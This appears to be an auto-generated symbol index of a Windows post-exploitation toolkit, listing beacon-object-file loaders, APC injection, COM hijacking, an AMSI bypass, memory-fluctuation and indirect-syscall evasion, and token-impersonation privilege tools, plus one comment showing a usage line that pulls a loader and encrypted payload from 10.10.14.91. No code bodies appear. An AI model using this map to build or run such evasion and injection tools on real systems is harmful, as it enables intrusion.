- `__imp_Sleep` (line 66) `extern void *__imp_Sleep;`
- `__imp_CloseHandle` (line 67) `extern void *__imp_CloseHandle;`
- `__imp_GetTickCount64` (line 68) `extern void *__imp_GetTickCount64;`
- `__imp_GetCurrentProcessId` (line 69) `extern void *__imp_GetCurrentProcessId;`

#### `loader2.c`
**Path:** `experiments/loader2.c`

**Functions:**
- `IsMemoryReadableSafe` (line 105) `static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)` - *=============== SAFE MEMORY VALIDATION ===============*
- `CorrectedAPCBasedInjection` (line 140) `static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)` - *=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============*
- `FunctionalCOMHijack` (line 238) `static BOOLEAN FunctionalCOMHijack()` - *=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============*
- `EnhancedVectoredExceptionHandler` (line 331) `static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)` - *=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============*
- `EnhancedAMSIBypass` (line 391) `static BOOLEAN EnhancedAMSIBypass()` - *=============== ENHANCED AMSI BYPASS ===============*
- `EnhancedMemoryFluctuationWithAdvancedVEH` (line 433) `static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()` - *=============== ENHANCED MEMORY FLUCTUATION ===============*
- `main` (line 489) `int main(int argc, char* argv[])` - *=============== MAIN APPLICATION - FULLY CORRECTED ===============*

**Macros:**
- `APC_TARGET_DLL` (line 37) `#define APC_TARGET_DLL`
- `REMOTE_THREADLESS_PORT` (line 38) `#define REMOTE_THREADLESS_PORT`
- `TRIGGER_FILE` (line 39) `#define TRIGGER_FILE`
- `MALICIOUS_CLSID` (line 42) `#define MALICIOUS_CLSID`
- `MALICIOUS_INTERFACE_IID` (line 43) `#define MALICIOUS_INTERFACE_IID`
- `REGISTRY_KEY_SOFTWARE_CLASSES` (line 44) `#define REGISTRY_KEY_SOFTWARE_CLASSES`
- `TRIGGER_CLASS` (line 45) `#define TRIGGER_CLASS`
- `VEH_EXCEPTION_CODE` (line 48) `#define VEH_EXCEPTION_CODE`
- `VEH_NONCONTINUABLE` (line 49) `#define VEH_NONCONTINUABLE`
- `VEH_SINGLE_STEP` (line 50) `#define VEH_SINGLE_STEP`

#### `getsystem.c`
**Path:** `getsystem.c`

**Functions:**
- `my_stricmp` (line 40) `static int my_stricmp(const char* s1, const char* s2)`
- `enable_debug_privilege` (line 53) `static BOOL enable_debug_privilege(HMODULE hAdvapi32, HMODULE hKernel32,
                        ...`
- `go` (line 88) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 16) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 25) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 27)

**Type_Aliases:**
- `dwSize` (line 26) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 21) `extern PVOID __imp_LoadLibraryA;` - *Solo símbolos que SÍ están en g_symbol_table estándar*
- `__imp_GetProcAddress` (line 22) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 23) `extern PVOID __imp_CloseHandle;`

#### `iat_resolve.c`
**Path:** `iat_resolve.c`

**Functions:**
- `fold_eq` (line 90) `static int fold_eq(const char *a, const char *b)`
- `all_digits` (line 102) `static int all_digits(const char *s)`
- `parse_u64` (line 114) `static unsigned long long parse_u64(const char *s)`
- `parse_hex` (line 124) `static unsigned long long parse_hex(const char *s)`
- `diag_name` (line 145) `static const char *diag_name(int code)`
- `starts_with_ci` (line 166) `static int starts_with_ci(const char *s, const char *prefix)`
- `validated_nt` (line 181) `static unsigned long long validated_nt(unsigned long long mod)`
- `load_exports` (line 198) `static int load_exports(unsigned long long mod, exports_t *e, int *diag)`
- `lookup_name_rva` (line 236) `static unsigned int lookup_name_rva(const exports_t *e, const char *name)`
- `lookup_ordinal_rva` (line 250) `static unsigned int lookup_ordinal_rva(const exports_t *e, unsigned int ord)`
- `is_forwarder` (line 260) `static int is_forwarder(const exports_t *e, unsigned int rva)`
- `split_forwarder` (line 266) `static int split_forwarder(const char *src, unsigned int maxlen,
                           char ...`
- `resolve_api_set` (line 294) `static unsigned long long resolve_api_set(const char *target, int depth, int *diag,
             ...`
- `resolve_rva` (line 337) `static unsigned long long resolve_rva(const exports_t *e, unsigned long long mod,
               ...`
- `resolve_export` (line 419) `static unsigned long long resolve_export(unsigned long long mod, const char *name,
              ...`
- `module_export_name` (line 435) `static int module_export_name(unsigned long long base, char *out, int cap)`
- `copy_label` (line 457) `static void copy_label(char *dst, int cap, const char *src)`
- `find_kernel32_base` (line 469) `static unsigned long long find_kernel32_base(unsigned long long host, int *diag,
                ...`
- `print_diag` (line 560) `static void print_diag(unsigned long long mod, const char *modname)`
- `parse_tokens` (line 583) `static int parse_tokens(const char *args, int alen,
                        char tokens[MAX_TOKEN...`
- `go` (line 613) `void go(char *args, int alen)`
- `long` (line 62) `typedef unsigned long long (*gen_fn8)(unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long, unsigned long long);`
- `HMODULE` (line 87) `static HMODULE (*g_getmodulehandle)(LPCSTR);`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 12) `#define WIN32_LEAN_AND_MEAN`
- `DOS_ELFANEW` (line 19) `#define DOS_ELFANEW`
- `NT_OPT_MAGIC` (line 20) `#define NT_OPT_MAGIC`
- `NT_SIZE_OF_IMAGE` (line 21) `#define NT_SIZE_OF_IMAGE`
- `NT_EXPORT_DD` (line 22) `#define NT_EXPORT_DD`
- `NT_IMPORT_DD` (line 23) `#define NT_IMPORT_DD`
- `IID_NAME` (line 24) `#define IID_NAME`
- `IID_FIRSTTHUNK` (line 25) `#define IID_FIRSTTHUNK`
- `IID_SIZE` (line 26) `#define IID_SIZE`
- `IED_NAME` (line 27) `#define IED_NAME`
- `IED_BASE` (line 28) `#define IED_BASE`
- `IED_NUMFUNCS` (line 29) `#define IED_NUMFUNCS`
- `IED_NUMNAMES` (line 30) `#define IED_NUMNAMES`
- `IED_ADDROFFUNCS` (line 31) `#define IED_ADDROFFUNCS`
- `IED_ADDRNAMES` (line 32) `#define IED_ADDRNAMES`
- `IED_ADDRORDINALS` (line 33) `#define IED_ADDRORDINALS`
- `PE_SIGNATURE` (line 35) `#define PE_SIGNATURE`
- `PE32PLUS_MAGIC` (line 36) `#define PE32PLUS_MAGIC`
- `MAX_THUNKS` (line 38) `#define MAX_THUNKS`
- `MAX_DESCRIPTORS` (line 39) `#define MAX_DESCRIPTORS`
- `MAX_FORWARD_DEPTH` (line 40) `#define MAX_FORWARD_DEPTH`
- `MAX_TOKENS` (line 41) `#define MAX_TOKENS`
- `MAX_TOKEN_LEN` (line 42) `#define MAX_TOKEN_LEN`
- `MAX_ARGS` (line 43) `#define MAX_ARGS`
- `MAX_MODULE_LEN` (line 44) `#define MAX_MODULE_LEN`
- `MAX_FWD_STRING` (line 45) `#define MAX_FWD_STRING`
- `DIAG_NO_HOST` (line 47) `#define DIAG_NO_HOST`
- `DIAG_NO_IMPORT_DIR` (line 48) `#define DIAG_NO_IMPORT_DIR`
- `DIAG_NO_KERNEL32_DESC` (line 49) `#define DIAG_NO_KERNEL32_DESC`
- `DIAG_NO_IAT` (line 50) `#define DIAG_NO_IAT`
- `DIAG_IAT_EXHAUSTED` (line 51) `#define DIAG_IAT_EXHAUSTED`
- `DIAG_EXPORT_NOT_FOUND` (line 52) `#define DIAG_EXPORT_NOT_FOUND`
- `DIAG_NO_EXPORT_DIR` (line 53) `#define DIAG_NO_EXPORT_DIR`
- `DIAG_NO_NAMES` (line 54) `#define DIAG_NO_NAMES`
- `DIAG_FORWARD_MODULE` (line 55) `#define DIAG_FORWARD_MODULE`
- `DIAG_FORWARD_BAD` (line 56) `#define DIAG_FORWARD_BAD`
- `DIAG_FORWARD_DEPTH` (line 57) `#define DIAG_FORWARD_DEPTH`
- `DIAG_BAD_MODULE` (line 58) `#define DIAG_BAD_MODULE`
- `DIAG_NO_VQUERY` (line 59) `#define DIAG_NO_VQUERY`
- `DIAG_FORWARD_CYCLE` (line 60) `#define DIAG_FORWARD_CYCLE`

**Structs:**
- `exports_t` (line 67)
- `resolve_state_t` (line 81)

**Variables:**
- `__imp_GetModuleHandleA` (line 16) `extern PVOID __imp_GetModuleHandleA;`
- `__imp_VirtualQuery` (line 17) `extern PVOID __imp_VirtualQuery;`

#### `loader.c`
**Path:** `loader.c`

**Functions:**
- `my_stricmp` (line 99) `static int my_stricmp(const char *s1, const char *s2)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_memcpy` (line 112) `static void* my_memcpy(void* dst, const void* src, size_t len)`
- `emit_mov_rax_imm64` (line 120) `static unsigned char* emit_mov_rax_imm64(unsigned char* p, unsigned long long v)` - *--- Tiny x64 code emitters for persistent stubs --------------------*
- `emit_ret` (line 125) `static unsigned char* emit_ret(unsigned char* p)`
- `emit_mov_rcx_imm64` (line 126) `static unsigned char* emit_mov_rcx_imm64(unsigned char* p, unsigned long long v)`
- `emit_mov_rdx_imm64` (line 131) `static unsigned char* emit_mov_rdx_imm64(unsigned char* p, unsigned long long v)`
- `emit_mov_r8_imm64` (line 136) `static unsigned char* emit_mov_r8_imm64(unsigned char* p, unsigned long long v)`
- `emit_mov_dword_rcx_imm32` (line 141) `static unsigned char* emit_mov_dword_rcx_imm32(unsigned char* p, unsigned int v)`
- `emit_mov_ptr_rdx_rax` (line 146) `static unsigned char* emit_mov_ptr_rdx_rax(unsigned char* p)`
- `emit_xor_eax_eax` (line 150) `static unsigned char* emit_xor_eax_eax(unsigned char* p)`
- `emit_call_rax` (line 154) `static unsigned char* emit_call_rax(unsigned char* p)`
- `persist_page` (line 159) `static unsigned char* persist_page(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD))`
- `build_persistent_hooks` (line 167) `static BOOL build_persistent_hooks(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD...` - *Allocate persistent copies of the command line + argv values and build position-fixed stubs. Called while the COFF sections are still alive.*
- `build_thread_trampoline` (line 236) `static void build_thread_trampoline(LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWOR...`
- `my_strcpy` (line 254) `static void my_strcpy(char* dst, const char* src)`
- `my_atoi` (line 259) `static int my_atoi(const char* str)`
- `ParseArgs` (line 268) `static void ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...`
- `hookGetCommandLineW` (line 312) `LPWSTR hookGetCommandLineW()` - *================================ HOOKS ================================*
- `hookGetCommandLineA` (line 313) `LPSTR hookGetCommandLineA()`
- `hook__p___argv` (line 314) `char*** __cdecl hook__p___argv(void)`
- `hook__p___wargv` (line 315) `wchar_t*** __cdecl hook__p___wargv(void)`
- `hook__p___argc` (line 316) `int* __cdecl hook__p___argc(void)`
- `hook__wgetmainargs` (line 318) `int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)`
- `hook__getmainargs` (line 324) `int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)`
- `hookexit` (line 330) `int __cdecl hookexit(int status)`
- `hookExitProcess` (line 341) `void __stdcall hookExitProcess(UINT statuscode)`
- `masqueradeCmdline` (line 348) `void masqueradeCmdline()` - *================================ MASCARADA ================================*
- `GetNTHeaders` (line 445) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================*
- `GetPEDirectory` (line 457) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 467) `BOOL RepairIAT(PVOID modulePtr)`
- `my_stricmp` (line 524) `my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
...`
- `section_protection` (line 545) `static DWORD section_protection(DWORD ch)`
- `ApplyRelocations` (line 559) `static BOOL ApplyRelocations(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta)`
- `PELoader` (line 592) `void PELoader(char* data, DWORD datasize)`
- `GetData` (line 761) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DESCARGA ================================*
- `DecryptAES` (line 954) `void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT ================================*
- `go` (line 1023) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL BOF ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 12) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 39) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 42) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 57) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 58) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 59) `#define CALG_SHA_256`
- `CALG_AES_256` (line 60) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 62) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 63) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 64) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 65) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 66) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 67) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 68) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_BASE_RELOCATION_ENTRY` (line 32)
- `_MODULEINFO` (line 44)
- `DATA` (line 27) - *================================ TIPOS MANUALES ================================*

**Type_Aliases:**
- `12` (line 31) `typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;`
- `NTSTATUS` (line 36) `typedef LONG NTSTATUS;`
- `lpBaseOfDll` (line 43) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;` - *define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)*
- `HCRYPTPROV` (line 49) `typedef ULONG_PTR HCRYPTPROV;`
- `HCRYPTHASH` (line 51) `typedef ULONG_PTR HCRYPTHASH;`
- `HCRYPTKEY` (line 52) `typedef ULONG_PTR HCRYPTKEY;`
- `HINTERNET` (line 53) `typedef void* HINTERNET;`
- `ALG_ID` (line 54) `typedef WORD ALG_ID;`
- `INTERNET_PORT` (line 55) `typedef WORD INTERNET_PORT;`

**Variables:**
- `__imp_LoadLibraryA` (line 21) `extern PVOID __imp_LoadLibraryA;` - *Licensed under the AGPLv3 plus the NOAI terms of the AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI License (AGPL-NOAI-1.0). See the LICENSE file in this repository for the complete terms.  define WIN32_LEAN_AND_MEAN include <windows.h> include "beacon.h" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 22) `extern PVOID __imp_GetProcAddress;`

#### `loader_fluc.c`
**Path:** `loader_fluc.c`

**Functions:**
- `my_memcpy` (line 104) `static void* my_memcpy(void* d, const void* s, SIZE_T n)` - *================================ AUX CRT-FREE ================================*
- `my_stricmp` (line 105) `static int my_stricmp(const char* a, const char* b)`
- `VEH` (line 110) `static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)` - *================================ VEH ================================*
- `InstallHook` (line 134) `static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)` - *================================ TRAMPOLIN + HOOK SLEEP (sin remove/reinstall) ================================*
- `RemoveHook` (line 149) `static void RemoveHook(BYTE* target, BYTE* backup)`
- `flux_encrypt` (line 156) `static void flux_encrypt(void)`
- `flux_decrypt` (line 168) `static void flux_decrypt(void)`
- `HookedSleep` (line 180) `static void WINAPI HookedSleep(DWORD ms)`
- `GetNTHeaders` (line 202) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE LOADER (YA LO TENÍAS) ================================*
- `GetPEDirectory` (line 213) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 222) `BOOL RepairIAT(PVOID modulePtr)`
- `RunPE` (line 272) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `patch_sleep_import` (line 278) `static int patch_sleep_import(PVOID modulePtr, void *hook)`
- `section_protection_fluc` (line 308) `static DWORD section_protection_fluc(DWORD ch)`
- `ApplyRelocations_fluc` (line 322) `static BOOL ApplyRelocations_fluc(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta)`
- `find_host_text` (line 355) `static void find_host_text(LPVOID* outAddr, SIZE_T* outSize)`
- `PELoader` (line 384) `void PELoader(char* data, DWORD datasize)`
- `DecryptAES` (line 540) `void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT (YA LO TENÍAS) ================================*
- `GetData` (line 584) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DOWNLOAD (YA LO TENÍAS) ================================*
- `ParseArgs` (line 673) `static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO...` - *================================ PARSER ARGS ================================*
- `go` (line 702) `void go(char *args, int alen)` - *================================ GO ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 12) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 49) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 50) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 52) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 53) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 54) `#define CALG_SHA_256`
- `CALG_AES_256` (line 55) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 57) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 58) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 59) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 60) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 61) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 62) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 63) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_MODULEINFO` (line 47)
- `DATA` (line 89) - *================================ TIPOS ================================*
- `SLEEP_HOOK` (line 90)
- `FLUX_CTX` (line 91)

**Type_Aliases:**
- `HINTERNET` (line 19) `typedef void* HINTERNET;` - *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*
- `HCRYPTPROV` (line 20) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 21) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 22) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 23) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 24) `typedef WORD ALG_ID;`
- `LPCWSTR` (line 25) `typedef const wchar_t* LPCWSTR;`
- `LPWSTR` (line 26) `typedef wchar_t* LPWSTR;`
- `LPCSTR` (line 27) `typedef const char* LPCSTR;`
- `LPSTR` (line 28) `typedef char* LPSTR;`
- `LONG` (line 29) `typedef long LONG;`
- `DWORD` (line 30) `typedef unsigned long DWORD;`
- `WORD` (line 31) `typedef unsigned short WORD;`
- `LPVOID` (line 32) `typedef void* LPVOID;`
- `HANDLE` (line 33) `typedef void* HANDLE;`
- `BOOL` (line 34) `typedef int BOOL;`
- `UINT` (line 35) `typedef unsigned int UINT;`
- `DWORD_PTR` (line 36) `typedef unsigned long long DWORD_PTR;`
- `LPDWORD` (line 37) `typedef DWORD* LPDWORD;`
- `LPBYTE` (line 38) `typedef BYTE* LPBYTE;`
- `LPCVOID` (line 39) `typedef const void* LPCVOID;`
- `HINTERNET` (line 40) `typedef void* HINTERNET;`
- `HCRYPTPROV` (line 41) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 42) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 43) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 44) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 45) `typedef WORD ALG_ID;`
- `LPDWORD_PTR` (line 46) `typedef DWORD_PTR* LPDWORD_PTR;`
- `lpBaseOfDll` (line 47) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;`

**Variables:**
- `__imp_LoadLibraryA` (line 68) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS (BOF) ================================*
- `__imp_GetProcAddress` (line 69) `extern PVOID __imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 70) `extern PVOID __imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 71) `extern PVOID __imp_VirtualFree;`
- `__imp_VirtualProtect` (line 72) `extern PVOID __imp_VirtualProtect;`
- `__imp_Sleep` (line 73) `extern PVOID __imp_Sleep;`
- `__imp_CreateThread` (line 74) `extern PVOID __imp_CreateThread;`
- `__imp_WaitForSingleObject` (line 75) `extern PVOID __imp_WaitForSingleObject;`
- `__imp_CloseHandle` (line 76) `extern PVOID __imp_CloseHandle;`
- `__imp_MultiByteToWideChar` (line 77) `extern PVOID __imp_MultiByteToWideChar;`
- `__imp_WideCharToMultiByte` (line 78) `extern PVOID __imp_WideCharToMultiByte;`
- `__imp_LocalAlloc` (line 79) `extern PVOID __imp_LocalAlloc;`
- `__imp_LocalFree` (line 80) `extern PVOID __imp_LocalFree;`
- `__imp_RtlZeroMemory` (line 81) `extern PVOID __imp_RtlZeroMemory;`
- `__imp_RtlCopyMemory` (line 82) `extern PVOID __imp_RtlCopyMemory;`
- `__imp_GetCurrentProcess` (line 83) `extern PVOID __imp_GetCurrentProcess;`
- `__imp_GetModuleHandleA` (line 84) `extern PVOID __imp_GetModuleHandleA;`

#### `shellcodeloader.c`
**Path:** `shellcodeloader.c`

**Functions:**
- `my_memcpy` (line 102) `static void* my_memcpy(void* dst, const void* src, size_t len)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_strlen` (line 109) `static int my_strlen(const char* str)`
- `my_atoi` (line 115) `static int my_atoi(const char* str)`
- `ParseArgs` (line 124) `static void ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...`
- `HashStringFowlerNollVoVariant1aA` (line 164) `ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)` - *================================ HASHING FNV-1a ================================*
- `HashStringFowlerNollVoVariant1aW` (line 173) `ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)`
- `_GetModuleHandle` (line 185) `HMODULE _GetModuleHandle(ULONG dllHash)` - *================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================*
- `_GetProcAddress` (line 202) `FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)`
- `GetData` (line 248) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...`
- `find_syscall_gadget` (line 371) `static BYTE* find_syscall_gadget(HMODULE mod)` - *================================ SYSCALLS INDIRECTOS ================================*
- `get_ssn` (line 391) `static DWORD get_ssn(BYTE* fn)`
- `build_indirect_stub` (line 401) `static void* build_indirect_stub(BYTE* buf, DWORD ssn, void* gadget)`
- `findMemoryHole` (line 417) `UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size, void* ntAlloc)` - *================================ BÚSQUEDA DE MEMORY HOLE ================================*
- `go` (line 442) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 12) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 27) `#define NT_SUCCESS(Status)`
- `InitializeObjectAttributes` (line 50) `#define InitializeObjectAttributes(p, n, a, r, s)`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 240) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 241) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 242) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 243) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 244) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 245) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 246) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_CLIENT_ID` (line 30)
- `_UNICODE_STRING` (line 35)
- `_OBJECT_ATTRIBUTES` (line 41)
- `_PEB_LDR_DATA` (line 62) - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `_LDR_MODULE` (line 68)
- `_PEB` (line 84)
- `DATA` (line 234) - *================================ DESCARGA (reutilizada de tu loader) ================================*

**Type_Aliases:**
- `NTSTATUS` (line 25) `typedef LONG NTSTATUS;` - *================================ TIPOS NECESARIOS ================================*
- `UniqueProcess` (line 29) `typedef struct _CLIENT_ID { PVOID UniqueProcess;` - *ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif*
- `Length` (line 34) `typedef struct _UNICODE_STRING { USHORT Length;`
- `Length` (line 40) `typedef struct _OBJECT_ATTRIBUTES { ULONG Length;`
- `Reserved1` (line 62) `typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];` - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `InLoadOrderModuleList` (line 67) `typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;`
- `Reserved1` (line 83) `typedef struct _PEB { BYTE Reserved1[2];`
- `HINTERNET` (line 238) `typedef void* HINTERNET;`

**Variables:**
- `__imp_LoadLibraryA` (line 19) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 20) `extern PVOID __imp_GetProcAddress;`

#### `sudo.c`
**Path:** `sudo.c`

**Functions:**
- `my_stricmp` (line 43) `static int my_stricmp(const char* s1, const char* s2)`
- `args_request_revert` (line 56) `static int args_request_revert(const char* args, int alen)`
- `go` (line 73) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 16) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 28) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 30)

**Type_Aliases:**
- `dwSize` (line 29) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 21) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 22) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 23) `extern PVOID __imp_CloseHandle;`
- `__imp_FreeLibrary` (line 24) `extern PVOID __imp_FreeLibrary;`
- `__imp_ImpersonateLoggedOnUser` (line 25) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 26) `extern PVOID __imp_RevertToSelf;`

### H (1 files)

#### `beacon.h`
**Path:** `beacon.h`

**Imported by:** `getsystem.c`, `iat_resolve.c`, `loader.c`, `loader_fluc.c`, `shellcodeloader.c`

**Macros:**
- `BEACON_H` (line 13) `#define BEACON_H`
- `CALLBACK_OUTPUT` (line 33) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 34) `#define CALLBACK_ERROR`

**Structs:**
- `datap` (line 17)

### SH (1 files)

#### `build.sh`
**Path:** `build.sh`

*No symbols extracted*
